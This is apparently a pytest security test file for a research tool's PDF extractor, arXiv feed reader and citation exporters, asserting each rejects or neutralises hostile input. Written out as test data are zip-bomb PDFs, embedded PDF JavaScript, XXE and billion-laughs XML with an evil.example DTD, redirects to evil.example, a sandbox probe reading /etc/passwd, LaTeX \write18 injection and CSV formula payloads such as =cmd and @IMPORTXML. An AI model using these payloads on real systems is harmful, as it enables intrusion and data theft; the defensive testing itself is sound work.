"""Part B (T-407): Independent adversarial review of PRISM's PDF, arXiv, and citation readers.

Covers:
- Hostile PDFs: encrypted (user & empty password), cut off, no text, zip bomb
  unpacking to gigabytes, 1,001 pages, circular object/page/XObject loops,
  scripts and attachments (catalog AND page-level /AA /Annots), non-PDF files,
  symlinks and non-regular files instead of regular files
- Sandbox confinement: verify the exact Seatbelt + RLIMIT_FSIZE sandbox used by
  extract.py blocks reading host/private files, writing files, network connections,
  and subprocess execution
- arXiv reader: XML feeds with DTD/XXE/billion-laughs/HTML entities, redirects to
  other hosts/schemes/ports/paths and redirect loops, compressed responses,
  huge (>2MB) streamed answers, cut/truncated XML, query injection, rate-limit lock
- Citations (BibTeX, CSV, Markdown): hostile titles with braces/LaTeX/injection/
  newlines/bidi, CSV formula cells (= + - @ | % fullwidth whitespace), unverified
  and withdrawn notes, deterministic keys
"""

import asyncio
import csv
import gzip
import io
import json
import os
import tempfile
import time
import zlib
from datetime import date
from pathlib import Path
from uuid import uuid4

import httpx
import pytest
from pypdf import PdfWriter

from atlas.agents.forge.sandbox import PYTHON, SANDBOX
from atlas.agents.prism import arxiv, citations, extract
from atlas.core.process import limited

# ---------------------------------------------------------------------------
# Helpers to synthesize raw valid & hostile PDFs in memory
# ---------------------------------------------------------------------------


def _raw_pdf(
    objects: list[bytes], root_obj: int = 1, trailer_extra: bytes = b""
) -> bytes:
    """Assemble a minimal PDF 1.4 with valid xref table and %%EOF."""
    buf = bytearray(b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n")
    offsets = [0]
    for i, body in enumerate(objects, 1):
        offsets.append(len(buf))
        buf += f"{i} 0 obj\n".encode() + body + b"\nendobj\n"
    xref_pos = len(buf)
    buf += f"xref\n0 {len(objects) + 1}\n0000000000 65535 f \n".encode()
    for off in offsets[1:]:
        buf += f"{off:010d} 00000 n \n".encode()
    buf += (
        f"trailer\n<< /Size {len(objects) + 1} /Root {root_obj} 0 R ".encode()
        + trailer_extra
        + f">>\nstartxref\n{xref_pos}\n%%EOF\n".encode()
    )
    return bytes(buf)


def _simple_text_pdf(text: str = "Synthetic paper text for testing.") -> bytes:
    stream = f"BT /F1 12 Tf 72 720 Td ({text}) Tj ET".encode()
    return _raw_pdf(
        [
            b"<< /Type /Catalog /Pages 2 0 R >>",
            b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 4 0 R >> >> /Contents 5 0 R >>",
            b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
            f"<< /Length {len(stream)} >>\nstream\n".encode() + stream + b"\nendstream",
        ]
    )


def _flate_stream_obj(raw_payload: bytes) -> bytes:
    comp = zlib.compress(raw_payload, level=9)
    return (
        f"<< /Filter /FlateDecode /Length {len(comp)} >>\nstream\n".encode()
        + comp
        + b"\nendstream"
    )


# ---------------------------------------------------------------------------
# 1. Hostile PDFs
# ---------------------------------------------------------------------------


async def test_hostile_pdf_encrypted_cutoff_notext_nonpdf(tmp_path: Path):
    # Sanity check: valid synthetic PDF extracts cleanly
    good = tmp_path / "good.pdf"
    good.write_bytes(_simple_text_pdf("Synthetic baseline passage."))
    out = await extract.extract(good)
    assert out.pages == 1
    assert any("Synthetic baseline passage." in p.text for p in out.passages)

    # 1. Encrypted PDF (with password) -> Unreadable("encrypted")
    enc_pw = tmp_path / "enc_pw.pdf"
    w1 = PdfWriter()
    w1.append(io.BytesIO(good.read_bytes()))
    w1.encrypt("userpass", "ownerpass")
    buf1 = io.BytesIO()
    w1.write(buf1)
    enc_pw.write_bytes(buf1.getvalue())
    with pytest.raises(extract.Unreadable) as e1:
        await extract.extract(enc_pw)
    assert e1.value.reason == extract.REASONS["encrypted"]

    # 2. Encrypted PDF with EMPTY user password -> MUST STILL be refused as encrypted!
    enc_empty = tmp_path / "enc_empty.pdf"
    w2 = PdfWriter()
    w2.append(io.BytesIO(good.read_bytes()))
    w2.encrypt("", "ownerpass")
    buf2 = io.BytesIO()
    w2.write(buf2)
    enc_empty.write_bytes(buf2.getvalue())
    with pytest.raises(extract.Unreadable) as e2:
        await extract.extract(enc_empty)
    assert e2.value.reason == extract.REASONS["encrypted"]

    # 3. Cut off / truncated PDF (missing %%EOF) -> Unreadable("broken")
    cut = tmp_path / "cutoff.pdf"
    cut.write_bytes(good.read_bytes()[:-40])
    with pytest.raises(extract.Unreadable) as e3:
        await extract.extract(cut)
    assert e3.value.reason == extract.REASONS["broken"]

    # 4. Cut off mid-stream with %%EOF appended -> Unreadable("broken")
    cut_eof = tmp_path / "cutoff_eof.pdf"
    cut_eof.write_bytes(good.read_bytes()[:180] + b"\n%%EOF\n")
    with pytest.raises(extract.Unreadable) as e4:
        await extract.extract(cut_eof)
    assert e4.value.reason == extract.REASONS["broken"]

    # 5. No-text PDF (valid vector drawing only, no text operators) -> Unreadable("no_text")
    no_text = tmp_path / "notext.pdf"
    draw = b"0 0 100 100 re S"
    no_text.write_bytes(
        _raw_pdf(
            [
                b"<< /Type /Catalog /Pages 2 0 R >>",
                b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
                b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >>",
                f"<< /Length {len(draw)} >>\nstream\n".encode() + draw + b"\nendstream",
            ]
        )
    )
    with pytest.raises(extract.Unreadable) as e5:
        await extract.extract(no_text)
    assert e5.value.reason == extract.REASONS["no_text"]

    # 6. Files that are NOT PDFs -> Unreadable("type" | "broken")
    for name, payload in (
        ("plain.pdf", b"Just plain text, not a PDF at all."),
        ("png.pdf", b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR"),
        ("zip.pdf", b"PK\x03\x04\x14\x00\x00\x00\x08\x00fakezip"),
        ("empty.pdf", b""),
        ("fake_header.pdf", b"%PDF-1.7\nrandom garbage\n%%EOF\n"),
    ):
        p = tmp_path / name
        p.write_bytes(payload)
        with pytest.raises(extract.Unreadable) as err:
            await extract.extract(p)
        assert err.value.reason in (
            extract.REASONS["type"],
            extract.REASONS["broken"],
        )


async def test_hostile_pdf_zip_bomb_and_1001_pages_and_loops(tmp_path: Path):
    # 1. Zip bomb unpacking to >1 GB across reused FlateDecode stream (~120 KB on disk)
    # 10 pages each referencing a 120 MB compressed stream -> ~1.2 GB unpacked!
    bomb_stream = _flate_stream_obj(b" " * (120 * 1024 * 1024))
    bomb_objs = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids ["
        + b" ".join(f"{4 + i} 0 R".encode() for i in range(10))
        + b"] /Count 10 >>",
        bomb_stream,
    ]
    for _ in range(10):
        bomb_objs.append(
            b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 3 0 R >>"
        )
    bomb_pdf = tmp_path / "bomb_gb.pdf"
    bomb_pdf.write_bytes(_raw_pdf(bomb_objs))
    assert bomb_pdf.stat().st_size < 500_000  # tiny on disk!
    with pytest.raises(extract.Unreadable) as eb:
        await extract.extract(bomb_pdf)
    assert eb.value.reason in (
        extract.REASONS["large"],
        extract.REASONS["memory"],
        extract.REASONS["time"],
    )

    # 2. Text bomb > 5 million characters in compressed stream -> Unreadable("large")
    text_bomb_stream = _flate_stream_obj(
        b"BT /F1 12 Tf 72 720 Td (" + b"A" * 5_500_000 + b") Tj ET"
    )
    text_bomb = tmp_path / "bomb_text.pdf"
    text_bomb.write_bytes(
        _raw_pdf(
            [
                b"<< /Type /Catalog /Pages 2 0 R >>",
                b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
                b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 4 0 R >> >> /Contents 5 0 R >>",
                b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
                text_bomb_stream,
            ]
        )
    )
    with pytest.raises(extract.Unreadable) as etb:
        await extract.extract(text_bomb)
    assert etb.value.reason in (
        extract.REASONS["large"],
        extract.REASONS["memory"],
    )

    # 3. 1,001 pages -> Unreadable("pages")
    n_pages = 1001
    stream = b"BT /F1 12 Tf 72 720 Td (Page.) Tj ET"
    kids = b" ".join(f"{5 + i} 0 R".encode() for i in range(n_pages))
    objs = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        f"<< /Type /Pages /Kids [{kids.decode()}] /Count {n_pages} >>".encode(),
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
        f"<< /Length {len(stream)} >>\nstream\n".encode() + stream + b"\nendstream",
    ]
    page_obj = b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 3 0 R >> >> /Contents 4 0 R >>"
    objs.extend([page_obj] * n_pages)
    p1001 = tmp_path / "pages_1001.pdf"
    p1001.write_bytes(_raw_pdf(objs))
    with pytest.raises(extract.Unreadable) as ep:
        await extract.extract(p1001)
    assert ep.value.reason == extract.REASONS["pages"]

    # 4. Circular /Pages tree loop -> refused cleanly without hanging
    loop_pages = tmp_path / "loop_pages.pdf"
    loop_pages.write_bytes(
        _raw_pdf(
            [
                b"<< /Type /Catalog /Pages 2 0 R >>",
                b"<< /Type /Pages /Kids [2 0 R] /Count 1 >>",
            ]
        )
    )
    with pytest.raises(extract.Unreadable):
        await extract.extract(loop_pages)

    # 5. Circular /XObject Form calling itself -> refused cleanly without hanging
    form_stream = b"/Self Do"
    page_stream = b"/Self Do"
    loop_xobj = tmp_path / "loop_xobj.pdf"
    loop_xobj.write_bytes(
        _raw_pdf(
            [
                b"<< /Type /Catalog /Pages 2 0 R >>",
                b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
                b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /XObject << /Self 4 0 R >> >> /Contents 5 0 R >>",
                f"<< /Type /XObject /Subtype /Form /BBox [0 0 100 100] /Resources << /XObject << /Self 4 0 R >> >> /Length {len(form_stream)} >>\nstream\n".encode()
                + form_stream
                + b"\nendstream",
                f"<< /Length {len(page_stream)} >>\nstream\n".encode()
                + page_stream
                + b"\nendstream",
            ]
        )
    )
    with pytest.raises(extract.Unreadable):
        await extract.extract(loop_xobj)

    # 6. Circular indirect reference (1 -> 2 -> 1) -> refused cleanly
    loop_ref = tmp_path / "loop_ref.pdf"
    loop_ref.write_bytes(_raw_pdf([b"2 0 R", b"1 0 R"]))
    with pytest.raises(extract.Unreadable):
        await extract.extract(loop_ref)


async def test_hostile_pdf_scripts_attachments_catalog_and_page_level(tmp_path: Path):
    stream = b"BT /F1 12 Tf 72 720 Td (Readable body text.) Tj ET"

    # 1. Catalog-level /OpenAction JavaScript -> extracted safely WITH warning
    cat_js = tmp_path / "catalog_js.pdf"
    cat_js.write_bytes(
        _raw_pdf(
            [
                b"<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (app.alert('pwn')) >> >>",
                b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
                b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 4 0 R >> >> /Contents 5 0 R >>",
                b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
                f"<< /Length {len(stream)} >>\nstream\n".encode()
                + stream
                + b"\nendstream",
            ]
        )
    )
    res_cat = await extract.extract(cat_js)
    assert any("Readable body text." in p.text for p in res_cat.passages)
    assert any("scripts or attachments" in w for w in res_cat.warnings)

    # 2. Page-level /AA JavaScript and /Annots /FileAttachment -> should ALSO warn!
    page_js = tmp_path / "page_js_attach.pdf"
    page_js.write_bytes(
        _raw_pdf(
            [
                b"<< /Type /Catalog /Pages 2 0 R >>",
                b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
                (
                    b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
                    b"/AA << /O << /S /JavaScript /JS (app.alert('page')) >> >> "
                    b"/Annots [6 0 R] "
                    b"/Resources << /Font << /F1 4 0 R >> >> /Contents 5 0 R >>"
                ),
                b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
                f"<< /Length {len(stream)} >>\nstream\n".encode()
                + stream
                + b"\nendstream",
                b"<< /Type /Annot /Subtype /FileAttachment /Rect [0 0 10 10] /Contents (payload) >>",
            ]
        )
    )
    res_page = await extract.extract(page_js)
    assert any("Readable body text." in p.text for p in res_page.passages)
    assert any("scripts or attachments" in w for w in res_page.warnings), (
        f"Page-level /AA script & /FileAttachment annotation produced no warning: {res_page.warnings}"
    )


async def test_hostile_pdf_symlink_instead_of_regular_file_refused(tmp_path: Path):
    """T-407 B: 'a link instead of a file' must be refused, never followed."""
    real_pdf = tmp_path / "real.pdf"
    real_pdf.write_bytes(_simple_text_pdf("Secret target PDF content."))
    link_pdf = tmp_path / "symlink.pdf"
    link_pdf.symlink_to(real_pdf)

    with pytest.raises(extract.Unreadable) as err:
        await extract.extract(link_pdf)
    assert err.value.reason == extract.REASONS["missing"], (
        f"Symlink was followed or wrong reason: {err.value.reason}"
    )

    # Symlink to /dev/zero must NOT read 30 MB from device node
    dev_link = tmp_path / "devzero.pdf"
    dev_link.symlink_to(Path("/dev/zero"))
    with pytest.raises(extract.Unreadable) as err_dev:
        await extract.extract(dev_link)
    assert err_dev.value.reason == extract.REASONS["missing"], (
        f"Symlink to /dev/zero was followed (reason: {err_dev.value.reason})"
    )

    # Named pipe (FIFO) must not block and must be refused as non-regular file
    fifo = tmp_path / "pipe.pdf"
    os.mkfifo(fifo)
    with pytest.raises(extract.Unreadable) as err_fifo:
        await asyncio.wait_for(extract.extract(fifo), timeout=5)
    assert err_fifo.value.reason == extract.REASONS["missing"]


# ---------------------------------------------------------------------------
# 2. Sandbox confinement: cannot read host files, write files, connect, or exec
# ---------------------------------------------------------------------------


async def test_extract_sandbox_blocks_read_write_network_and_exec(tmp_path: Path):
    if not SANDBOX.exists():
        pytest.skip("macOS sandbox-exec not present")

    secret_file = tmp_path / "host_secret.txt"
    secret_file.write_text("TOP_SECRET_HOST_DATA_407\n")
    outside_write = tmp_path / "escaped_write.txt"

    probe_code = f"""
import json, os, resource, socket, subprocess, sys
resource.setrlimit(resource.RLIMIT_FSIZE, (0, 0))
results = {{}}

def check(name, fn):
    try:
        fn()
        results[name] = "ALLOWED"
    except BaseException as exc:
        results[name] = f"BLOCKED:{{type(exc).__name__}}"

# 1. Read host file outside workdir
check("read_host_secret", lambda: open({str(secret_file)!r}, "rb").read())
check("read_etc_passwd", lambda: open("/etc/passwd", "rb").read())

# 2. Write outside workdir & inside workdir & write 1 byte in work/tmp
check("write_outside", lambda: open({str(outside_write)!r}, "wb").write(b"x"))
check("write_workdir", lambda: open("escape.txt", "wb").write(b"x"))
def write_tmp_byte():
    f = open("tmp/onebyte.txt", "wb")
    try:
        f.write(b"x")
        f.flush()
    finally:
        f.close()
check("write_tmp_byte", write_tmp_byte)
check("create_zero_byte_tmp", lambda: open("tmp/empty.txt", "wb").close())

# 3. Network outbound (localhost & external) + bind
def net_local():
    s = socket.socket()
    s.settimeout(1)
    try:
        s.connect(("127.0.0.1", 5433))
    finally:
        s.close()
check("net_localhost", net_local)

def net_ext():
    s = socket.socket()
    s.settimeout(1)
    try:
        s.connect(("1.1.1.1", 80))
    finally:
        s.close()
check("net_external", net_ext)

# 4. Exec another binary
check("exec_bin_echo", lambda: subprocess.run(["/bin/echo", "hi"], check=True))

sys.stdout.write(json.dumps(results))
"""
    with tempfile.TemporaryDirectory(prefix="atlas-pdf-probe-") as folder:
        work = Path(folder).resolve()
        (work / "tmp").mkdir(mode=0o700)
        probe = work / "probe.py"
        probe.write_text(probe_code, encoding="utf-8")
        cmd = [
            str(SANDBOX),
            "-p",
            extract.read_only(work),
            str(PYTHON),
            "-I",
            "-B",
            "-S",
            str(probe),
        ]
        rc, out, err = await limited(
            cmd,
            b"",
            timeout=15,
            rss_mb=256,
            limit=65536,
            cwd=work,
            env={"HOME": str(work), "TMPDIR": str(work / "tmp"), "LC_ALL": "C"},
        )
        assert rc == 0, f"Probe exited {rc}: {err.decode(errors='replace')}"
        res = json.loads(out.decode())
        assert res["read_host_secret"].startswith("BLOCKED:")
        assert res["read_etc_passwd"].startswith("BLOCKED:")
        assert res["write_outside"].startswith("BLOCKED:")
        assert res["write_workdir"].startswith("BLOCKED:")
        assert res["write_tmp_byte"].startswith("BLOCKED:")
        assert res["net_localhost"].startswith("BLOCKED:")
        assert res["net_external"].startswith("BLOCKED:")
        assert res["exec_bin_echo"].startswith("BLOCKED:")
        assert not outside_write.exists()
        # T-407 B: "The sandbox lets nothing read, write or connect."
        # Creating a 0-byte file in work/tmp is ALSO a write if policy(work) allows file-write*!
        assert res["create_zero_byte_tmp"].startswith("BLOCKED:"), (
            f"Sandbox allowed creating a 0-byte file inside work/tmp: {res}"
        )


# ---------------------------------------------------------------------------
# 3. arXiv reader: entities, redirects, huge & cut answers, query safety
# ---------------------------------------------------------------------------


def test_arxiv_feeds_entities_truncated_huge_and_query_injection():
    # 1. Billion laughs entity expansion -> SourceError("form")
    billion_laughs = b"""<?xml version="1.0"?>
<!DOCTYPE feed [
  <!ENTITY a "aaaaaaaaaa">
  <!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">
]>
<feed xmlns="http://www.w3.org/2005/Atom"><title>&b;</title></feed>"""
    with pytest.raises(arxiv.SourceError) as e_bl:
        arxiv.parse_feed(billion_laughs)
    assert e_bl.value.reason == arxiv.REASONS["form"]

    # 2. XXE external file entity -> SourceError("form")
    xxe = b"""<?xml version="1.0"?>
<!DOCTYPE feed [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<feed xmlns="http://www.w3.org/2005/Atom"><entry><id>http://arxiv.org/abs/2401.00001v1</id><title>&xxe;</title></entry></feed>"""
    with pytest.raises(arxiv.SourceError) as e_xxe:
        arxiv.parse_feed(xxe)
    assert e_xxe.value.reason == arxiv.REASONS["form"]

    # 3. Parameter entity DTD -> SourceError("form")
    pe = b"""<?xml version="1.0"?>
<!DOCTYPE feed [<!ENTITY % pe SYSTEM "http://evil.example/dtd"> %pe;]>
<feed xmlns="http://www.w3.org/2005/Atom"/>"""
    with pytest.raises(arxiv.SourceError) as e_pe:
        arxiv.parse_feed(pe)
    assert e_pe.value.reason == arxiv.REASONS["form"]

    # 4. Undeclared HTML entity (&nbsp;) -> SourceError("form")
    html_ent = b'<feed xmlns="http://www.w3.org/2005/Atom"><entry><id>http://arxiv.org/abs/2401.00001v1</id><title>A&nbsp;B</title></entry></feed>'
    with pytest.raises(arxiv.SourceError) as e_he:
        arxiv.parse_feed(html_ent)
    assert e_he.value.reason == arxiv.REASONS["form"]

    # 5. Huge (> 2 MB) answer -> SourceError("size")
    huge = (
        b'<feed xmlns="http://www.w3.org/2005/Atom"><entry>'
        b"<id>http://arxiv.org/abs/2401.00001v1</id><title>T</title><summary>"
        + b"a" * (arxiv.MOST_BYTES + 100)
        + b"</summary></entry></feed>"
    )
    with pytest.raises(arxiv.SourceError) as e_sz:
        arxiv.parse_feed(huge)
    assert e_sz.value.reason == arxiv.REASONS["size"]

    # 6. Cut/truncated XML -> SourceError("form")
    cut = b'<feed xmlns="http://www.w3.org/2005/Atom"><entry><id>http://arxiv.org/abs/2401.00001v1</id><title>Cut off'
    with pytest.raises(arxiv.SourceError) as e_cut:
        arxiv.parse_feed(cut)
    assert e_cut.value.reason == arxiv.REASONS["form"]

    # 7. Deeply nested XML (> 50 levels) -> SourceError("form")
    deep = (
        b'<feed xmlns="http://www.w3.org/2005/Atom">'
        + b"<a>" * 60
        + b"</a>" * 60
        + b"</feed>"
    )
    with pytest.raises(arxiv.SourceError) as e_dp:
        arxiv.parse_feed(deep)
    assert e_dp.value.reason == arxiv.REASONS["form"]

    # 8. Query injection does not pass field prefixes or operators
    url = arxiv.build_query("au:Smith ANDNOT cat:cs.LG OR ti:secret", 10)
    assert url.startswith("https://export.arxiv.org/api/query?")
    assert "ANDNOT" not in url
    assert "au%3A" not in url and "au:" not in url


async def test_arxiv_fetch_redirects_huge_stream_and_compression(monkeypatch):
    monkeypatch.setattr(arxiv, "PAUSE", 0.0)
    base_url = "https://export.arxiv.org/api/query?search_query=all:test&max_results=1"

    # 1. Redirects to another host, HTTP downgrade, port, userinfo, different path, protocol-relative
    for bad_loc in (
        "https://evil.example/api/query",
        "http://export.arxiv.org/api/query",
        "https://export.arxiv.org:8443/api/query",
        "https://user@export.arxiv.org/api/query",
        "https://export.arxiv.org/other/path",
        "//evil.example/api/query",
    ):
        transport = httpx.MockTransport(
            lambda req, loc=bad_loc: httpx.Response(302, headers={"Location": loc})
        )
        with pytest.raises(arxiv.SourceError) as err:
            await arxiv.fetch(base_url, transport=transport)
        assert err.value.reason == arxiv.REASONS["host"], (
            f"Redirect {bad_loc!r} not stopped as host"
        )

    # 2. Too many same-host redirects (>2) -> SourceError("status")
    loop_transport = httpx.MockTransport(
        lambda req: httpx.Response(302, headers={"Location": base_url})
    )
    with pytest.raises(arxiv.SourceError) as e_loop:
        await arxiv.fetch(base_url, transport=loop_transport)
    assert e_loop.value.reason == arxiv.REASONS["status"]

    # 3. Compressed response (gzip bomb protection) -> SourceError("form")
    gzip_transport = httpx.MockTransport(
        lambda req: httpx.Response(
            200,
            headers={"Content-Encoding": "gzip"},
            content=gzip.compress(b"<feed/>"),
        )
    )
    with pytest.raises(arxiv.SourceError) as e_gz:
        await arxiv.fetch(base_url, transport=gzip_transport)
    assert e_gz.value.reason == arxiv.REASONS["form"]

    # 4. Huge (> 2 MB) streamed response -> SourceError("size")
    class HugeStream(httpx.AsyncByteStream):
        async def __aiter__(self):
            chunk = b"x" * 100_000
            for _ in range(25):  # 2.5 MB
                yield chunk

    huge_transport = httpx.MockTransport(
        lambda req: httpx.Response(200, stream=HugeStream())
    )
    with pytest.raises(arxiv.SourceError) as e_huge:
        await arxiv.fetch(base_url, transport=huge_transport)
    assert e_huge.value.reason == arxiv.REASONS["size"]

    # 5. Cut/connection-reset stream -> SourceError("offline")
    class CutStream(httpx.AsyncByteStream):
        async def __aiter__(self):
            yield b'<feed xmlns="http://www.w3.org/2005/Atom"><entry>'
            raise httpx.RemoteProtocolError("peer closed connection")

    cut_transport = httpx.MockTransport(
        lambda req: httpx.Response(200, stream=CutStream())
    )
    with pytest.raises(arxiv.SourceError) as e_cut:
        await arxiv.fetch(base_url, transport=cut_transport)
    assert e_cut.value.reason == arxiv.REASONS["offline"]


# ---------------------------------------------------------------------------
# 4. BibTeX, CSV, and Markdown citations with hostile titles
# ---------------------------------------------------------------------------


def test_citations_bibtex_csv_markdown_hostile_titles():
    hostile_papers = [
        citations.Citation(
            id=uuid4(),
            title=r'Title } ,\n  author = {Injected}, \write18{id} $100% & #1 _ ~ ^ "q"'
            + "\n@misc{pwn,title={x}}",
            authors=["Alice Smith and Bob Jones", "Evil } , title = {Pwned"],
            kind="article",
            year=2025,
            venue=r"Conf {2025} & \input{/etc/passwd}",
            doi='10.1234/abc{def}\\ghi"jkl',
            arxiv_id="2401.00001",
            url='https://example.org/p?a=1&b={evil}"',
            published_on=date(2025, 1, 15),
            identifiers="unverified",
            publication_status="withdrawn",
        ),
        citations.Citation(
            id=uuid4(),
            title="=cmd|' /C calc'!A0",
            authors=["=SUM(1,2)", "+1+1"],
            kind="preprint",
            year=2024,
            venue="-2+3",
            identifiers="verified",
            publication_status="current",
        ),
        citations.Citation(
            id=uuid4(),
            title='\t\u202e@IMPORTXML("http://evil", "//a")\r\n=1+1,injected',
            authors=["\uff1d1+1"],
            kind="other",
            url="javascript:alert(1)",
            identifiers="unverified",
            publication_status="superseded",
        ),
    ]

    # 1. BibTeX: exact entry count, balanced braces, no injected fields/entries, unverified/withdrawn notes
    bib = citations.bibtex(hostile_papers)
    assert bib.count("@article{") + bib.count("@misc{") == 3
    assert "@misc{pwn" not in bib
    assert r"\write18{" not in bib
    assert r"\input{" not in bib
    # Braces must balance across the entire BibTeX output (ignoring escaped \{ and \})
    stripped = bib.replace(r"\{", "").replace(r"\}", "")
    depth = 0
    for ch in stripped:
        if ch == "{":
            depth += 1
        elif ch == "}":
            depth -= 1
            assert depth >= 0, f"Unbalanced closing brace in BibTeX:\n{bib}"
    assert depth == 0, f"Unclosed brace in BibTeX:\n{bib}"
    assert "note = {withdrawn; identifier not verified}" in bib
    assert "note = {superseded by a newer version; identifier not verified}" in bib
    # Verified + current entry must have NO "identifier not verified" note
    entries = bib.strip().split("\n\n")
    assert len(entries) == 3
    assert "identifier not verified" not in entries[1]

    # 2. CSV: formula cells neutralized, exact 4 lines (header + 3 rows), no row injection
    csv_out = citations.csv_text(hostile_papers)
    rows = list(csv.reader(io.StringIO(csv_out)))
    assert len(rows) == 4
    for row in rows[1:]:
        for cell in row:
            assert not cell.startswith(
                ("=", "+", "-", "@", "|", "%", "\uff1d", "\uff0b", "\uff0d", "\uff20")
            ), f"Unescaped spreadsheet formula cell in CSV: {cell!r}"
    assert rows[2][0].startswith("'=cmd")
    assert rows[3][0].startswith("'@IMPORTXML")

    # 3. Markdown: javascript: link stripped, special chars escaped
    md = citations.markdown(hostile_papers)
    assert "javascript:" not in md.lower()
    assert "Withdrawn; identifier not verified." in md


async def test_extract_oversized_missing_directory_and_arxiv_rate_limit(
    tmp_path: Path, monkeypatch
):
    # 1. File > 30 MB -> Unreadable("size") without invoking sandbox
    big = tmp_path / "over30mb.pdf"
    big.touch()
    os.truncate(big, extract.MOST_BYTES + 2)
    with pytest.raises(extract.Unreadable) as e_big:
        await extract.extract(big)
    assert e_big.value.reason == extract.REASONS["size"]

    # 2. Missing path and directory path -> Unreadable("missing")
    with pytest.raises(extract.Unreadable) as e_miss:
        await extract.extract(tmp_path / "does_not_exist.pdf")
    assert e_miss.value.reason == extract.REASONS["missing"]

    d = tmp_path / "folder.pdf"
    d.mkdir()
    with pytest.raises(extract.Unreadable) as e_dir:
        await extract.extract(d)
    assert e_dir.value.reason == extract.REASONS["missing"]

    # 3. arXiv rate-limit lock enforces PAUSE between consecutive requests,
    #    and parse_feed builds URL from validated ID (ignoring malicious <link>) and detects withdrawn
    monkeypatch.setattr(arxiv, "PAUSE", 0.25)
    feed_xml = b"""<?xml version="1.0" encoding="UTF-8"?>
<feed xmlns="http://www.w3.org/2005/Atom" xmlns:arxiv="http://arxiv.org/schemas/atom">
  <entry>
    <id>http://arxiv.org/abs/2401.00001v2</id>
    <title>Synthetic Withdrawn Paper</title>
    <summary>This paper has been withdrawn by the authors due to an error.</summary>
    <author><name>Ada Example</name></author>
    <link href="javascript:alert(1)" rel="alternate" type="text/html"/>
    <published>2024-01-01T00:00:00Z</published>
    <updated>2024-02-01T00:00:00Z</updated>
  </entry>
</feed>"""
    transport = httpx.MockTransport(
        lambda req: httpx.Response(200, stream=httpx.ByteStream(feed_xml))
    )
    url = "https://export.arxiv.org/api/query?id_list=2401.00001v2&max_results=1"
    t0 = time.monotonic()
    raw1 = await arxiv.fetch(url, transport=transport)
    raw2 = await arxiv.fetch(url, transport=transport)
    elapsed = time.monotonic() - t0
    assert elapsed >= 0.20, (
        f"Rate-limit lock did not pause between requests ({elapsed:.3f}s)"
    )
    assert raw1 == raw2
    cands = arxiv.parse_feed(raw1)
    assert len(cands) == 1
    assert cands[0].url == "https://arxiv.org/abs/2401.00001v2"
    assert cands[0].publication_status == "withdrawn"
